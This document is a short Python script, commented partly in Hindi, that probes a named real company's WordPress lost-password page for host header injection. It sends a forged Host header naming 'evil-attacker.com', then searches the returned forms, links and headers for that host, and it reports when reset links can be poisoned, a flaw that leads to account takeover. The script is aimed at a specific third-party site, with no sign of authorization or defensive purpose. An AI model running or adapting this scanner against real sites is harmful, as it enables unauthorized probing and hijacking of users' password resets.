import requests
from bs4 import BeautifulSoup # HTML Parsing ke liye
from urllib3.exceptions import InsecureRequestWarning
import colorama
from colorama import Fore, Style

colorama.init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://everphone.com/wp-login.php?action=lostpassword" # Targeting Lost Password Page
INJECT_HOST = "evil-attacker.com"

def sniper_scan():
    print(Fore.CYAN + f"[*] Launching Sniper Scan on: {TARGET}")
    print(Fore.CYAN + f"[*] Attempting to poison links with: {INJECT_HOST}")
    
    headers = {
        "Host": INJECT_HOST,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
    }

    try:
        # Request bhejna
        response = requests.get(TARGET, headers=headers, verify=False, timeout=10)
        
        print(Fore.YELLOW + f"[*] Server Responded with Status: {response.status_code}")

        # HTML Analysis (Soup)
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Check 1: Form Actions (Sabse important)
        forms = soup.find_all('form')
        vuln_found = False

        print(Fore.WHITE + "\n--- Analyzing HTML Structure ---")
        
        for form in forms:
            action = form.get('action')
            if action and INJECT_HOST in action:
                print(Fore.GREEN + Style.BRIGHT + f"[!!!] VULNERABLE FORM ACTION FOUND: {action}")
                vuln_found = True
            elif action:
                print(Fore.BLUE + f"[-] Safe Form Action: {action}")

        # Check 2: All Links (a tags)
        links = soup.find_all('a')
        for link in links:
            href = link.get('href')
            if href and INJECT_HOST in href:
                print(Fore.GREEN + Style.BRIGHT + f"[!!!] VULNERABLE LINK FOUND: {href}")
                vuln_found = True

        # Check 3: Raw Reflection in Headers
        for key, value in response.headers.items():
            if INJECT_HOST in value:
                 print(Fore.GREEN + Style.BRIGHT + f"[!!!] HEADER REFLECTION: {key}: {value}")
                 vuln_found = True

        if not vuln_found:
            print(Fore.RED + "\n[-] No reflected links found. The server is accepting the header but using an internal absolute URL (Hardcoded).")
            print(Fore.WHITE + "    This means the site is likely SECURE against basic Host Header Injection.")
        else:
            print(Fore.GREEN + "\n[+] TARGET IS VULNERABLE! You can poison links.")

    except Exception as e:
        print(Fore.RED + f"Error: {e}")

if __name__ == "__main__":
    # Note: Install beautifulsoup4 if not present: pip install beautifulsoup4
    sniper_scan()
